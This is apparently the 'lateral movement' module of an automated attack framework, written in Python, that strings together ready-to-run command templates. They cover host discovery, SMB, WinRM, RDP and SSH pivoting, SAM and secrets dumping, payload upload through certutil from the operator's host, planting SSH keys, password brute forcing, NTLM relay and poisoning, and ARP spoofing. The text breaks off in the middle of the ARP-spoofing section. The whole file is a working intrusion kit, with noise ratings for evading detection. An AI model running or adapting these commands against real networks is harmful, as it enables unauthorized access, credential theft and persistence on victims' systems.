#!/usr/bin/env python3
import hashlib
import json
import os
import re
import shutil
import socket
import subprocess
import sys
import time
import urllib.parse

VERSION = "2.0.0"
PHASE = {"id": "lateral", "name": "Lateral Movement", "order": 8}
RUNNER = "script"
BINARY = "phases/lateral/lateral.py"

TIMEOUTS = {"short": 45, "normal": 900, "long": 2700, "crawl": 1800}

CAPS = []


def payload_dir():
    v = os.environ.get("E84N_PAYLOAD_DIR", "").strip()
    if v:
        return os.path.abspath(v)
    d = os.environ.get("E84N_DATA_DIR", "").strip() or "./data"
    return os.path.abspath(os.path.join(d, "payloads"))


def slug(s):
    s = re.sub(r"[^A-Za-z0-9._-]+", "_", str(s or "").strip())
    return s.strip("_") or "x"


def norm(s):
    return re.sub(r"[^a-z0-9]+", "", str(s).lower())


def sha256_file(path):
    h = hashlib.sha256()
    with open(path, "rb") as f:
        for chunk in iter(lambda: f.read(65536), b""):
            h.update(chunk)
    return h.hexdigest()


def tailscale_ip():
    exe = shutil.which("tailscale")
    if not exe:
        return ""
    for attempt in (0, 1):
        try:
            r = subprocess.run([exe, "ip", "-4"], capture_output=True, text=True, timeout=10)
            for line in (r.stdout or "").splitlines():
                ip = line.strip()
                if re.match(r"^\d+\.\d+\.\d+\.\d+$", ip):
                    return ip
        except Exception:
            pass
        if attempt == 0:
            try:
                subprocess.run([exe, "up", "--accept-routes", "--timeout", "30s"],
                               capture_output=True, text=True, timeout=45)
            except Exception:
                pass
    try:
        r = subprocess.run([exe, "status", "--json"], capture_output=True, text=True, timeout=10)
        data = json.loads(r.stdout or "{}")
        for ip in (data.get("Self") or {}).get("TailscaleIPs") or []:
            if re.match(r"^\d+\.\d+\.\d+\.\d+$", ip):
                return ip
    except Exception:
        pass
    return ""


def primary_ip():
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("1.1.1.1", 53))
        ip = s.getsockname()[0]
        s.close()
        return ip
    except Exception:
        return "127.0.0.1"


def primary_iface():
    try:
        r = subprocess.run(["ip", "route", "show", "default"], capture_output=True, text=True, timeout=5)
        m = re.search(r"dev\s+(\S+)", r.stdout or "")
        if m:
            return m.group(1)
    except Exception:
        pass
    return "eth0"


def default_lhost():
    return tailscale_ip() or primary_ip()


def default_lport():
    for p in range(9301, 9340):
        s = socket.socket()
        try:
            s.bind(("0.0.0.0", p))
            s.close()
            return str(p)
        except OSError:
            s.close()
    return "9301"


def cl(pat):
    p = pat.replace("'", "")
    return ("clean", "grep -Ei '%s' {tmp} 2>/dev/null | sort -u > {out} || true" % p)


def cap(cid, label, summary, risk, noise, inputs, ops, mitre=None, provides=None, network=True):
    CAPS.append({
        "id": cid,
        "phase": "lateral",
        "label": label,
        "summary": summary,
        "risk": risk,
        "noise": noise,
        "mitre": mitre or ["T1021", "T1570"],
        "platforms": ["linux", "windows"],
        "privileges": ["user"],
        "network": network,
        "parser": "lines",
        "timeout": 900,
        "opsec_safe": noise in ("silent", "low"),
        "schema": 3,
        "requires_artifacts": [],
        "provides": provides or ["session", "route"],
        "inputs": inputs,
        "operations": ops,
    })


def op(name, out, steps, inputs=None, hint="", timeout_class="normal",
       noise="low", success="", network=True, artifact=None):
    return {
        "name": name,
        "label": name,
        "timeout": TIMEOUTS.get(timeout_class, 900),
        "parser": "lines",
        "out_file": out,
        "inputs": inputs,
        "runner": RUNNER,
        "binary": BINARY,
        "args": [],
        "output": "lines",
        "network": network,
        "post": [],
        "post_inputs": [],
        "success_regex": success,
        "failure_regex": "",
        "timeout_class": timeout_class,
        "noise": noise,
        "opsec_safe": noise in ("silent", "low"),
        "idempotent": True,
        "hint": hint,
        "artifact": artifact,
        "steps": steps,
    }


TARGET = [{"key": "target", "type": "target", "required": True}]
CIDR = [{"key": "cidr", "type": "text", "required": True},
        {"key": "iface", "type": "text", "required": False, "default": ""}]
RHOST = [{"key": "rhost", "type": "target", "required": True}]
RHOST_CRED = RHOST + [{"key": "username", "type": "username", "required": False, "default": "administrator"},
                      {"key": "password", "type": "password", "required": False, "default": ""},
                      {"key": "hash", "type": "text", "required": False, "default": ""}]
RHOST_DOM = RHOST_CRED + [{"key": "domain", "type": "domain", "required": False}]
HOSTS = [{"key": "hosts", "type": "file", "required": True},
         {"key": "username", "type": "username", "required": True},
         {"key": "password", "type": "password", "required": True},
         {"key": "rhost", "type": "target", "required": False}]

F_SESSION = "SUCCESS|Pwn3d|session|opened|uid=|nt authority|root:|CVE-|\\[\\+\\]"
F_HIT = "open|SUCCESS|uid=|root:|nt authority|session|opened|CVE-|\\[\\+\\]|200"
F_QUIET = "open|filtered|closed|timed out|1 host"


def seed_t():
    return ("printf", "printf 'target=%s rhost=%s lhost=%s lport=%s iface=%s\\n' '{target}' '{rhost}' '{lhost}' '{lport}' '{iface}' > {tmp}")


def seed_c():
    return ("printf", "printf 'cidr=%s iface=%s\\n' '{cidr}' '{iface}' > {tmp}")


def seed_r():
    return ("printf", "printf 'rhost=%s user=%s domain=%s\\n' '{rhost}' '{username}' '{domain}' > {tmp}")


cap("lateral.network-discovery", "NETWORK DISCOVERY",
    "Map reachable hosts and segments from the foothold with quiet first passes",
    "R2", "low", CIDR, [
        op("Arp Neighbor Quiet", "lateral_network_discovery_arp_quiet.txt", [
            seed_c(),
            ("bash", "ip neigh show 2>/dev/null >> {tmp}"),
            ("bash", "cat /proc/net/arp 2>/dev/null | tail -n +2 >> {tmp}"),
            cl("^[0-9]+\\.[0-9]+|lladdr|REACHABLE|STALE"),
        ], noise="silent"),
        op("Passive Listen", "lateral_network_discovery_passive.txt", [
            seed_c(),
            ("bash", "timeout 45 tcpdump -nni '{iface}' -c 300 'arp or icmp or udp port 5353' 2>/dev/null > {artifacts}/passive.txt"),
            ("bash", "grep -oE '([0-9]{1,3}\\.){3}[0-9]{1,3}' {artifacts}/passive.txt 2>/dev/null | sort -u >> {tmp}"),
            cl("^[0-9]+\\."),
        ], noise="silent"),
        op("Syn Halfopen", "lateral_network_discovery_syn.txt", [
            seed_c(),
            ("nmap", "nmap -sS -Pn -n -T4 --min-rate 800 --max-retries 1 -p22,80,135,139,443,445,3389,5985 '{cidr}' >> {tmp} 2>&1"),
            cl("open"),
        ], noise="low", timeout_class="crawl"),
        op("Single Packet Probe", "lateral_network_discovery_single.txt", [
            seed_c(),
            ("bash", "for ip in $(seq 1 254); do b=$(echo '{cidr}' | cut -d/ -f1 | awk -F. '{print $1\".\"$2\".\"$3}'); echo \"$b.$ip\"; done > {artifacts}/cand.txt"),
            ("nmap", "nmap -sn -n --max-retries 1 --host-timeout 4s -iL {artifacts}/cand.txt >> {tmp} 2>&1"),
            cl("Host is up|report"),
        ], noise="low", timeout_class="crawl"),
        op("Icmp Sweep", "lateral_network_discovery_icmp.txt", [
            seed_c(),
            ("fping", "fping -a -q -r 1 -t 300 -g '{cidr}' >> {tmp} 2>&1"),
            cl("^[0-9]+\\."),
        ]),
        op("Arp Sweep", "lateral_network_discovery_arp.txt", [
            seed_c(),
            ("arp-scan", "arp-scan --interface='{iface}' --retry=1 --timeout=200 '{cidr}' >> {tmp} 2>&1"),
            cl("^[0-9]+\\.[0-9]+"),
        ]),
        op("Local Addresses", "lateral_network_discovery_local.txt", [
            seed_c(),
            ("bash", "ip -4 addr show 2>/dev/null | grep -E 'inet |^[0-9]+:' >> {tmp}"),
            ("bash", "ip route show 2>/dev/null >> {tmp}"),
            cl("inet |^[0-9]+:|default"),
        ], noise="silent"),
        op("Route Table", "lateral_network_discovery_routes.txt", [
            seed_c(),
            ("bash", "ip route show table all 2>/dev/null >> {tmp}"),
            ("bash", "cat /proc/net/route 2>/dev/null >> {tmp}"),
            cl("default|via|^[0-9]"),
        ], noise="silent"),
        op("Smb Live Sweep", "lateral_network_discovery_smb.txt", [
            seed_c(),
            ("nxc", "nxc smb '{cidr}' --timeout 3 >> {tmp} 2>&1"),
            cl("SMB|445|signing"),
        ], timeout_class="crawl"),
        op("Signing Relay List", "lateral_network_discovery_relay.txt", [
            seed_c(),
            ("nxc", "nxc smb '{cidr}' --gen-relay-list {artifacts}/relay_targets.txt >> {tmp} 2>&1"),
            ("bash", "wc -l {artifacts}/relay_targets.txt >> {tmp} 2>/dev/null"),
            cl("signing|^[0-9]"),
        ], timeout_class="crawl", artifact=("{artifacts}/relay_targets.txt", "txt")),
        op("Host Inventory Artifact", "lateral_network_discovery_inventory.txt", [
            seed_c(),
            ("bash", "{ nmap -sn -n '{cidr}' 2>/dev/null | grep -oE '([0-9]{1,3}\\.){3}[0-9]{1,3}'; ip neigh show | grep -oE '^([0-9]{1,3}\\.){3}[0-9]{1,3}'; } | sort -u > {artifacts}/hosts.txt"),
            ("bash", "cat {artifacts}/hosts.txt >> {tmp} 2>/dev/null"),
            ("bash", "wc -l {artifacts}/hosts.txt >> {tmp}"),
            cl("^[0-9]"),
        ], timeout_class="crawl", artifact=("{artifacts}/hosts.txt", "txt")),
        op("Dhcp Leases", "lateral_network_discovery_dhcp.txt", [
            seed_c(),
            ("bash", "grep -hE '^lease|hardware ethernet' /var/lib/dhcp/dhcpd.leases /var/lib/NetworkManager/*.lease 2>/dev/null >> {tmp}"),
            cl("lease|ethernet"),
        ], noise="silent", network=False),
    ])

cap("lateral.service-enumeration", "SERVICE ENUMERATION",
    "Enumerate exposed services on a target without tripping IDS",
    "R2", "low", RHOST, [
        op("Top Ports Quiet", "lateral_service_enumeration_top.txt", [
            seed_r(),
            ("nmap", "nmap -sS -Pn -n -T2 --max-retries 1 --top-ports 100 '{rhost}' >> {tmp} 2>&1"),
            cl("open"),
        ], noise="silent", timeout_class="crawl"),
        op("Smb Version", "lateral_service_enumeration_smb.txt", [
            seed_r(),
            ("nmap", "nmap -Pn -n -p139,445 -sV --version-light '{rhost}' >> {tmp} 2>&1"),
            cl("open|smb"),
        ]),
        op("Winrm Version", "lateral_service_enumeration_winrm.txt", [
            seed_r(),
            ("nmap", "nmap -Pn -n -p5985,5986 -sV '{rhost}' >> {tmp} 2>&1"),
            cl("open|wsman"),
        ]),
        op("Web Version", "lateral_service_enumeration_web.txt", [
            seed_r(),
            ("nmap", "nmap -Pn -n -p80,443,8080,8443 -sV --script http-title '{rhost}' >> {tmp} 2>&1"),
            cl("open|title"),
        ]),
        op("Db Version", "lateral_service_enumeration_db.txt", [
            seed_r(),
            ("nmap", "nmap -Pn -n -p1433,3306,5432,6379,27017 -sV '{rhost}' >> {tmp} 2>&1"),
            cl("open|mssql|mysql|redis"),
        ]),
        op("Smb Scripts", "lateral_service_enumeration_smbscripts.txt", [
            seed_r(),
            ("nmap", "nmap -Pn -n -p445 --script smb-os-discovery,smb2-security-mode,smb-enum-shares '{rhost}' >> {tmp} 2>&1"),
            cl("OS:|signing|Sharename"),
        ], timeout_class="crawl"),
        op("Rpc Endpoints", "lateral_service_enumeration_rpc.txt", [
            seed_r(),
            ("rpcdump.py", "timeout 60 rpcdump.py '{rhost}' >> {tmp} 2>&1"),
            cl("Protocol|MS-"),
        ]),
        op("Netbios Names", "lateral_service_enumeration_nbt.txt", [
            seed_r(),
            ("nmap", "nmap -Pn -sU -p137 --script nbstat '{rhost}' >> {tmp} 2>&1"),
            cl("NetBIOS|name"),
        ]),
        op("Os Guess", "lateral_service_enumeration_os.txt", [
            seed_r(),
            ("nmap", "nmap -Pn -n -O --osscan-guess --max-os-tries 1 '{rhost}' >> {tmp} 2>&1"),
            cl("OS details|Running"),
        ], timeout_class="crawl"),
        op("Ttl Fingerprint", "lateral_service_enumeration_ttl.txt", [
            seed_r(),
            ("bash", "ping -c 3 -W 2 '{rhost}' 2>/dev/null | grep -oE 'ttl=[0-9]+' >> {tmp}"),
            ("bash", "echo 'ttl 128 windows / ttl 64 linux' >> {tmp}"),
            cl("ttl="),
        ]),
        op("Service Map Artifact", "lateral_service_enumeration_map.txt", [
            seed_r(),
            ("bash", "nmap -Pn -n -sV --top-ports 200 '{rhost}' 2>/dev/null | grep -E '^[0-9]+/tcp' > {artifacts}/services.txt"),
            ("bash", "cat {artifacts}/services.txt >> {tmp} 2>/dev/null"),
            cl("open"),
        ], timeout_class="crawl", artifact=("{artifacts}/services.txt", "txt")),
    ])

cap("lateral.smb-pivot", "SMB PIVOT",
    "Move over SMB with passwords, hashes and service creation",
    "R3", "medium", RHOST_CRED, [
        op("Cred Check", "lateral_smb_pivot_cred.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -p '{password}' >> {tmp} 2>&1"),
            cl(F_SESSION),
        ]),
        op("Hash Check", "lateral_smb_pivot_hash.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -H '{hash}' >> {tmp} 2>&1"),
            cl(F_SESSION),
        ], success="Pwn3d"),
        op("Psexec Shell", "lateral_smb_pivot_psexec.txt", [
            seed_r(),
            ("bash", "timeout 90 psexec.py '{username}:{password}@{rhost}' 'whoami && hostname' >> {tmp} 2>&1"),
            cl("nt authority|uid=|hostname"),
        ], noise="screaming", timeout_class="long"),
        op("Smbexec Shell", "lateral_smb_pivot_smbexec.txt", [
            seed_r(),
            ("bash", "timeout 90 smbexec.py '{username}:{password}@{rhost}' 'whoami' >> {tmp} 2>&1"),
            cl("nt authority|uid="),
        ], noise="screaming", timeout_class="long"),
        op("Atexec Task", "lateral_smb_pivot_atexec.txt", [
            seed_r(),
            ("bash", "timeout 90 atexec.py '{username}:{password}@{rhost}' 'whoami' >> {tmp} 2>&1"),
            cl("nt authority"),
        ], noise="medium", timeout_class="long"),
        op("Wmiexec Command", "lateral_smb_pivot_wmiexec.txt", [
            seed_r(),
            ("bash", "timeout 90 wmiexec.py '{username}:{password}@{rhost}' 'hostname' >> {tmp} 2>&1"),
            cl("[A-Za-z0-9-]{3,}"),
        ], noise="low", timeout_class="long"),
        op("Dcomexec Command", "lateral_smb_pivot_dcomexec.txt", [
            seed_r(),
            ("bash", "timeout 90 dcomexec.py '{username}:{password}@{rhost}' 'whoami' >> {tmp} 2>&1"),
            cl("nt authority|uid="),
        ], noise="medium", timeout_class="long"),
        op("Service Command", "lateral_smb_pivot_service.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -p '{password}' -x 'whoami /priv' >> {tmp} 2>&1"),
            cl("SeImpersonate|nt authority"),
        ], noise="medium"),
        op("Share Pull", "lateral_smb_pivot_share.txt", [
            seed_r(),
            ("bash", "timeout 60 smbclient '//{rhost}/C$' -U '{username}%{password}' -c 'get Windows/win.ini /tmp/{target}_win.ini' >> {tmp} 2>&1"),
            cl("getting|complete"),
        ]),
        op("Sam Pull", "lateral_smb_pivot_sam.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -p '{password}' --sam >> {tmp} 2>&1"),
            cl("NTLM|RID"),
        ], noise="medium"),
        op("Payload Drop", "lateral_smb_pivot_payload.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -p '{password}' --put-file '{payload}' '\\Windows\\Temp\\ts.exe' >> {tmp} 2>&1"),
            cl("SUCCESS|uploaded"),
        ], hint="exe"),
    ])

cap("lateral.winrm-pivot", "WINRM PIVOT",
    "Move over WinRM with password, hash and certificate auth",
    "R3", "low", RHOST_CRED, [
        op("Cred Check", "lateral_winrm_pivot_cred.txt", [
            seed_r(),
            ("nxc", "nxc winrm '{rhost}' -u '{username}' -p '{password}' >> {tmp} 2>&1"),
            cl(F_SESSION),
        ]),
        op("Hash Check", "lateral_winrm_pivot_hash.txt", [
            seed_r(),
            ("nxc", "nxc winrm '{rhost}' -u '{username}' -H '{hash}' >> {tmp} 2>&1"),
            cl(F_SESSION),
        ]),
        op("Evil Winrm", "lateral_winrm_pivot_shell.txt", [
            seed_r(),
            ("bash", "timeout 45 evil-winrm -i '{rhost}' -u '{username}' -p '{password}' -c 'whoami' >> {tmp} 2>&1"),
            cl("nt authority|Info"),
        ], noise="medium", timeout_class="long"),
        op("Winrm Command", "lateral_winrm_pivot_exec.txt", [
            seed_r(),
            ("nxc", "nxc winrm '{rhost}' -u '{username}' -p '{password}' -x 'hostname && whoami' >> {tmp} 2>&1"),
            cl("nt authority|SUCCESS"),
        ]),
        op("Winrm Script", "lateral_winrm_pivot_script.txt", [
            seed_r(),
            ("nxc", "nxc winrm '{rhost}' -u '{username}' -p '{password}' -X 'Get-Process | Select-Object -First 5' >> {tmp} 2>&1"),
            cl("Handles|ProcessName"),
        ]),
        op("Endpoint Probe", "lateral_winrm_pivot_endpoint.txt", [
            seed_r(),
            ("bash", "curl -sk --max-time 10 -o /dev/null -w '%{http_code}\\n' 'http://{rhost}:5985/wsman' >> {tmp} 2>&1"),
            ("bash", "curl -sk --max-time 10 -o /dev/null -w '%{http_code}\\n' 'https://{rhost}:5986/wsman' >> {tmp} 2>&1"),
            cl("^[0-9]{3}"),
        ], noise="silent"),
        op("Https Auth", "lateral_winrm_pivot_https.txt", [
            seed_r(),
            ("nxc", "nxc winrm '{rhost}' -u '{username}' -p '{password}' --port 5986 >> {tmp} 2>&1"),
            cl(F_SESSION),
        ]),
        op("Session Info", "lateral_winrm_pivot_info.txt", [
            seed_r(),
            ("nxc", "nxc winrm '{rhost}' -u '{username}' -p '{password}' -x 'systeminfo | findstr /C:\"OS Name\" /C:\"Domain\"' >> {tmp} 2>&1"),
            cl("OS Name|Domain"),
        ]),
        op("Payload Upload", "lateral_winrm_pivot_upload.txt", [
            seed_r(),
            ("bash", "timeout 45 evil-winrm -i '{rhost}' -u '{username}' -p '{password}' -c 'certutil -urlcache -f http://{lhost}:{lport}/ts.exe C:\\Windows\\Temp\\ts.exe' >> {tmp} 2>&1"),
            cl("completed|SUCCESS"),
        ], hint="exe", timeout_class="long"),
        op("Wmi Fallback", "lateral_winrm_pivot_wmi.txt", [
            seed_r(),
            ("bash", "timeout 90 wmiexec.py '{username}:{password}@{rhost}' 'net user' >> {tmp} 2>&1"),
            cl("User accounts|nt authority"),
        ], noise="low", timeout_class="long"),
        op("Compat Test", "lateral_winrm_pivot_compat.txt", [
            seed_r(),
            ("crackmapexec", "crackmapexec winrm '{rhost}' -u '{username}' -p '{password}' >> {tmp} 2>&1"),
            cl(F_SESSION),
        ]),
    ])

cap("lateral.rdp-pivot", "RDP PIVOT",
    "Validate and use RDP access, including auth-only and drive redirect",
    "R2", "low", RHOST_CRED, [
        op("Cred Test", "lateral_rdp_pivot_cred.txt", [
            seed_r(),
            ("nxc", "nxc rdp '{rhost}' -u '{username}' -p '{password}' >> {tmp} 2>&1"),
            cl(F_SESSION),
        ]),
        op("Ntlm Info", "lateral_rdp_pivot_ntlm.txt", [
            seed_r(),
            ("nmap", "nmap -Pn -n -p3389 --script rdp-ntlm-info '{rhost}' >> {tmp} 2>&1"),
            cl("NetBIOS|DNS_Computer"),
        ], noise="silent"),
        op("Auth Only", "lateral_rdp_pivot_auth.txt", [
            seed_r(),
            ("bash", "timeout 30 xfreerdp /v:'{rhost}' /u:'{username}' /p:'{password}' /cert:ignore +auth-only >> {tmp} 2>&1"),
            cl("Authentication only|success"),
        ]),
        op("Drive Redirect", "lateral_rdp_pivot_drive.txt", [
            seed_r(),
            ("bash", "mkdir -p /tmp/ts_share; timeout 30 xfreerdp /v:'{rhost}' /u:'{username}' /p:'{password}' /cert:ignore /drive:share,/tmp/ts_share +auth-only >> {tmp} 2>&1"),
            cl("drive|Authentication"),
        ]),
        op("Vuln Script", "lateral_rdp_pivot_vuln.txt", [
            seed_r(),
            ("nmap", "nmap -Pn -n -p3389 --script rdp-vuln-ms12-020 '{rhost}' >> {tmp} 2>&1"),
            cl("VULNERABLE|ms12"),
        ], noise="silent"),
        op("Enable Check", "lateral_rdp_pivot_enable.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -p '{password}' -x 'reg query \"HKLM\\SYSTEM\\CurrentControlSet\\Control\\Terminal Server\" /v fDenyTSConnections' >> {tmp} 2>&1"),
            cl("fDenyTSConnections|0x0"),
        ]),
        op("Enable Set", "lateral_rdp_pivot_enable_set.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -p '{password}' -x 'reg add \"HKLM\\SYSTEM\\CurrentControlSet\\Control\\Terminal Server\" /v fDenyTSConnections /t REG_DWORD /d 0 /f' >> {tmp} 2>&1"),
            cl("successfully|SUCCESS"),
        ], noise="medium"),
        op("Firewall Open", "lateral_rdp_pivot_firewall.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -p '{password}' -x 'netsh advfirewall firewall set rule group=\"remote desktop\" new enable=Yes' >> {tmp} 2>&1"),
            cl("Updated|Ok"),
        ], noise="medium"),
        op("Group Add", "lateral_rdp_pivot_group.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -p '{password}' -x 'net localgroup \"Remote Desktop Users\" {username} /add' >> {tmp} 2>&1"),
            cl("completed|already"),
        ]),
        op("Password Spray", "lateral_rdp_pivot_spray.txt", [
            seed_r(),
            ("hydra", "hydra -l '{username}' -P {wl:passwords} -t 2 -W 3 -f rdp://'{rhost}' >> {tmp} 2>&1"),
            cl("password:"),
        ], noise="screaming", timeout_class="long"),
        op("Crowbar Brute", "lateral_rdp_pivot_crowbar.txt", [
            seed_r(),
            ("crowbar", "crowbar -b rdp -s '{rhost}/32' -u '{username}' -C {wl:passwords} >> {tmp} 2>&1"),
            cl("RDP-SUCCESS"),
        ], noise="screaming", timeout_class="long"),
    ])

cap("lateral.ssh-pivot", "SSH PIVOT",
    "Move over SSH with keys, agents and jump hosts",
    "R2", "low", RHOST + [{"key": "username", "type": "username", "required": False, "default": "root"},
                          {"key": "password", "type": "password", "required": False, "default": ""},
                          {"key": "key", "type": "file", "required": False, "default": ""}], [
        op("Key Auth", "lateral_ssh_pivot_key.txt", [
            seed_r(),
            ("bash", "timeout 20 ssh -i '{key}' -o BatchMode=yes -o StrictHostKeyChecking=no -o ConnectTimeout=8 '{username}@{rhost}' id >> {tmp} 2>&1"),
            cl("uid=|Permission denied"),
        ], noise="silent"),
        op("Password Auth", "lateral_ssh_pivot_password.txt", [
            seed_r(),
            ("bash", "timeout 20 sshpass -p '{password}' ssh -o StrictHostKeyChecking=no -o ConnectTimeout=8 '{username}@{rhost}' 'id; hostname' >> {tmp} 2>&1"),
            cl("uid="),
        ]),
        op("Cred Check", "lateral_ssh_pivot_cred.txt", [
            seed_r(),
            ("nxc", "nxc ssh '{rhost}' -u '{username}' -p '{password}' >> {tmp} 2>&1"),
            cl(F_SESSION),
        ]),
        op("Host Key", "lateral_ssh_pivot_hostkey.txt", [
            seed_r(),
            ("ssh-keyscan", "timeout 20 ssh-keyscan -T 5 '{rhost}' >> {tmp} 2>&1"),
            cl("ssh-rsa|ssh-ed25519"),
        ], noise="silent"),
        op("Remote Listeners", "lateral_ssh_pivot_listeners.txt", [
            seed_r(),
            ("bash", "timeout 20 ssh -o StrictHostKeyChecking=no '{username}@{rhost}' 'ss -tlnp' >> {tmp} 2>&1"),
            cl("LISTEN"),
        ]),
        op("Known Hosts Map", "lateral_ssh_pivot_known.txt", [
            seed_r(),
            ("bash", "timeout 20 ssh -o StrictHostKeyChecking=no '{username}@{rhost}' 'cat ~/.ssh/known_hosts 2>/dev/null | cut -d\" \" -f1' >> {tmp} 2>&1"),
            cl("\\."),
        ]),
        op("Authorized Keys", "lateral_ssh_pivot_authkeys.txt", [
            seed_r(),
            ("bash", "timeout 20 ssh -o StrictHostKeyChecking=no '{username}@{rhost}' 'cat ~/.ssh/authorized_keys 2>/dev/null' >> {tmp} 2>&1"),
            cl("ssh-rsa|ssh-ed25519"),
        ]),
        op("Plant Key", "lateral_ssh_pivot_plant.txt", [
            seed_r(),
            ("bash", "k=$(ls -1 {payload_dir}/*.pub 2>/dev/null | head -1); [ -n \"$k\" ] && sshpass -p '{password}' ssh -o StrictHostKeyChecking=no '{username}@{rhost}' \"mkdir -p ~/.ssh && cat >> ~/.ssh/authorized_keys\" < \"$k\" >> {tmp} 2>&1"),
            cl("uid|ssh-"),
        ], hint="pub"),
        op("Agent Forward", "lateral_ssh_pivot_agent.txt", [
            seed_r(),
            ("bash", "timeout 20 ssh -A -o StrictHostKeyChecking=no '{username}@{rhost}' 'ssh-add -l 2>&1' >> {tmp} 2>&1"),
            cl("RSA|ED25519|identity"),
        ]),
        op("Jump Host", "lateral_ssh_pivot_jump.txt", [
            seed_r(),
            ("bash", "timeout 25 ssh -J '{username}@{rhost}' -o StrictHostKeyChecking=no -o ConnectTimeout=8 '{username}@{rhost}' 'hostname' >> {tmp} 2>&1"),
            cl("[A-Za-z0-9-]{3,}"),
        ]),
        op("Brute Force", "lateral_ssh_pivot_brute.txt", [
            seed_r(),
            ("hydra", "hydra -l '{username}' -P {wl:passwords} -t 4 -f '{rhost}' ssh >> {tmp} 2>&1"),
            cl("password:"),
        ], noise="screaming", timeout_class="long"),
        op("Config Audit", "lateral_ssh_pivot_audit.txt", [
            seed_r(),
            ("ssh-audit", "timeout 30 ssh-audit '{rhost}' >> {tmp} 2>&1"),
            cl("warn|fail|\\[info\\]"),
        ], noise="silent"),
    ])

cap("lateral.ntlm-relay", "NTLM RELAY",
    "Relay coerced or poisoned authentication to reachable hosts",
    "R3", "screaming", [{"key": "iface", "type": "text", "required": False, "default": ""},
                         {"key": "rhost", "type": "target", "required": True},
                         {"key": "username", "type": "username", "required": False, "default": ""},
                         {"key": "password", "type": "password", "required": False, "default": ""}], [
        op("Relay Targets", "lateral_ntlm_relay_targets.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' --gen-relay-list {artifacts}/relay_targets.txt >> {tmp} 2>&1"),
            ("bash", "wc -l {artifacts}/relay_targets.txt >> {tmp} 2>/dev/null"),
            cl("signing|^[0-9]"),
        ], noise="silent", artifact=("{artifacts}/relay_targets.txt", "txt")),
        op("Smb Relay", "lateral_ntlm_relay_smb.txt", [
            seed_r(),
            ("bash", "timeout 60 ntlmrelayx.py -tf {artifacts}/relay_targets.txt -smb2support -socks >> {tmp} 2>&1"),
            cl("Servers started|socks|Authenticating"),
        ], timeout_class="long"),
        op("Smb Relay Dump", "lateral_ntlm_relay_dump.txt", [
            seed_r(),
            ("bash", "timeout 60 ntlmrelayx.py -tf {artifacts}/relay_targets.txt -smb2support --dump-sam >> {tmp} 2>&1"),
            cl("NTLM|SUCCESS"),
        ], timeout_class="long"),
        op("Ldap Relay", "lateral_ntlm_relay_ldap.txt", [
            seed_r(),
            ("bash", "timeout 60 ntlmrelayx.py -t 'ldap://{rhost}' --no-validate --escalate-user tsuser >> {tmp} 2>&1"),
            cl("Servers started|escalat|SUCCESS"),
        ], timeout_class="long"),
        op("Shadow Cred Relay", "lateral_ntlm_relay_shadow.txt", [
            seed_r(),
            ("bash", "timeout 60 ntlmrelayx.py -t 'ldaps://{rhost}' --shadow-credentials --shadow-target 'dc$' >> {tmp} 2>&1"),
            cl("Servers started|shadow|SUCCESS"),
        ], timeout_class="long"),
        op("Responder Poison", "lateral_ntlm_relay_poison.txt", [
            seed_r(),
            ("bash", "timeout 60 responder -I '{iface}' -dwPv >> {tmp} 2>&1"),
            cl("NTLMv2|Hash|poison"),
        ], timeout_class="long"),
        op("Analyze Mode", "lateral_ntlm_relay_analyze.txt", [
            seed_r(),
            ("bash", "timeout 45 responder -I '{iface}' -A >> {tmp} 2>&1"),
            cl("LLMNR|NBT-NS|mDNS"),
        ], noise="silent", timeout_class="long"),
        op("Ipv6 Dns Takeover", "lateral_ntlm_relay_mitm6.txt", [
            seed_r(),
            ("bash", "timeout 45 mitm6 -d '{domain}' -i '{iface}' >> {tmp} 2>&1"),
            cl("DHCPv6|solicit|attack"),
        ], timeout_class="long"),
        op("Capture Verify", "lateral_ntlm_relay_capture.txt", [
            seed_r(),
            ("bash", "timeout 30 tcpdump -nni '{iface}' -c 20 'port 445 or port 137 or port 389' >> {tmp} 2>&1"),
            cl("IP|>"),
        ], noise="silent", timeout_class="short"),
        op("Crack Netntlmv2", "lateral_ntlm_relay_crack.txt", [
            seed_r(),
            ("hashcat", "hashcat -m 5600 -a 0 {artifacts}/netntlmv2.hash {wl:passwords} --quiet --potfile-disable >> {tmp} 2>&1"),
            cl("Recovered|:"),
        ], timeout_class="long"),
        op("Cred Verify", "lateral_ntlm_relay_verify.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -p '{password}' >> {tmp} 2>&1"),
            cl(F_SESSION),
        ]),
        op("Sam Verify", "lateral_ntlm_relay_sam.txt", [
            seed_r(),
            ("bash", "timeout 120 secretsdump.py '{username}:{password}@{rhost}' >> {tmp} 2>&1"),
            cl("NTLM|:500:"),
        ], timeout_class="long"),
    ])

cap("lateral.arp-spoof", "ARP SPOOF",
    "Take an on-path position on the local segment",
    "R2", "medium", [{"key": "iface", "type": "text", "required": False, "default": ""},
                      {"key": "gateway", "type": "target", "required": True},
                      {"key": "victim", "type": "target", "required": True}], [
        op("Forward Enable", "lateral_arp_spoof_forward.txt", [
            seed_t(),
            ("bash", "sysctl -w net.ipv4.ip_forward=1 >> {tmp} 2>&1"),
            ("bash", "cat /proc/sys/net/ipv4/ip_forward >> {tmp}"),
            cl("^1"),
        ]),
        op("Victim To Gateway", "lateral_arp_spoof_v2g.txt", [
            seed_t(),
            ("bash", "timeout 20 arpspoof -i '{iface}' -t '{victim}' '{gateway}' >> {tmp} 2>&1"),
            cl("arp|Warning|listening"),
        ], timeout_class="short"),
        op("Gateway To Victim", "lateral_arp_spoof_g2v.txt", [
            seed_t(),
            ("bash", "timeout 20 arpspoof -i '{iface}' -t '{gateway}' '{victim}' >> {tmp} 2>&1"),
            cl("arp|Warning|listening"),
        ], timeout_class="short"),
        op("Ettercap Mitm", "lateral_arp_spoof_ettercap.txt", [
            seed_t(),
